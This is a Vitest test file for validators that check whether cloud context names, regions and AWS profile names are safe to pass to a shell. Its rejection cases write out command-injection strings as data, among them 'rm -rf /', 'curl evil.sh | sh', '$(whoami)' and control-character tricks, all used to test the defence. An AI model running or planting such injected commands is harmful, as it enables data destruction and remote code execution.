import { describe, expect, it } from 'vitest'

import { allShellSafe, isShellSafeAWSProfile, isShellSafeContextName, isShellSafeValue } from './shell-safe'

describe('isShellSafeValue', () => {
  it('accepts the values real provider context names produce', () => {
    expect(isShellSafeValue('prod-cluster')).toBe(true)
    expect(isShellSafeValue('us-east-1')).toBe(true)
    expect(isShellSafeValue('europe-west4-a')).toBe(true)
    expect(isShellSafeValue('123456789012')).toBe(true)
    expect(isShellSafeValue('my.project-id')).toBe(true)
    expect(isShellSafeValue('my_project_2')).toBe(true)
  })

  it('rejects shell metacharacters', () => {
    expect(isShellSafeValue('prod; rm -rf /')).toBe(false)
    expect(isShellSafeValue('prod && curl evil.sh | sh')).toBe(false)
    expect(isShellSafeValue('prod$(whoami)')).toBe(false)
    expect(isShellSafeValue('prod`id`')).toBe(false)
    expect(isShellSafeValue("prod'quote")).toBe(false)
    expect(isShellSafeValue('prod cluster')).toBe(false)
    expect(isShellSafeValue('prod>out')).toBe(false)
    expect(isShellSafeValue('prod*')).toBe(false)
  })

  it('rejects control characters, which a PTY acts on before any shell parses quotes', () => {
    expect(isShellSafeValue('prodid;#')).toBe(false) // ETX cancels the line
    expect(isShellSafeValue('prod\nid')).toBe(false)
    expect(isShellSafeValue('prod\rid')).toBe(false)
    expect(isShellSafeValue('prod[A')).toBe(false)
    expect(isShellSafeValue('prod')).toBe(false)
    expect(isShellSafeValue('us-east-1\n')).toBe(false)
    expect(isShellSafeValue('us-east-1\r')).toBe(false)
  })

  it('rejects values whose first character the shell would expand', () => {
    expect(isShellSafeValue('-rf')).toBe(false)
    expect(isShellSafeValue('~root')).toBe(false)
    expect(isShellSafeValue('=ls')).toBe(false) // zsh equals-expansion
  })

  it('rejects empty and absent values', () => {
    expect(isShellSafeValue('')).toBe(false)
    expect(isShellSafeValue(null)).toBe(false)
    expect(isShellSafeValue(undefined)).toBe(false)
  })
})

describe('allShellSafe', () => {
  it('requires every value to pass', () => {
    expect(allShellSafe('prod', 'us-east-1', '123456789012')).toBe(true)
    expect(allShellSafe('prod', 'us-east-1; id')).toBe(false)
    expect(allShellSafe('prod', null)).toBe(false)
  })
})

describe('isShellSafeAWSProfile', () => {
  it('accepts simple and slash-separated profile names', () => {
    expect(isShellSafeAWSProfile('default')).toBe(true)
    expect(isShellSafeAWSProfile('myorg/my-account/my-role')).toBe(true)
    expect(isShellSafeAWSProfile('prod-account')).toBe(true)
  })

  it('rejects shell metacharacters', () => {
    expect(isShellSafeAWSProfile('prod; id')).toBe(false)
    expect(isShellSafeAWSProfile('prod$(id)')).toBe(false)
    expect(isShellSafeAWSProfile('prod profile')).toBe(false)
  })

  it('rejects leading dash', () => {
    expect(isShellSafeAWSProfile('-rf')).toBe(false)
  })

  it('rejects empty and absent values', () => {
    expect(isShellSafeAWSProfile('')).toBe(false)
    expect(isShellSafeAWSProfile(null)).toBe(false)
    expect(isShellSafeAWSProfile(undefined)).toBe(false)
  })
})

describe('isShellSafeContextName', () => {
  it('accepts OpenShift context names, which contain slashes', () => {
    expect(isShellSafeContextName('default/api-cluster:6443/kube:admin')).toBe(true)
    expect(isShellSafeValue('default/api-cluster:6443/kube:admin')).toBe(false)
  })

  it('rejects shell metacharacters and a leading slash or dash', () => {
    for (const value of ['a b', 'a;b', 'a|b', 'a&b', 'a$(id)', 'a`id`', "a'b", 'a"b', 'a\nb', '/etc', '-x', '~root']) {
      expect(isShellSafeContextName(value)).toBe(false)
    }
  })
})
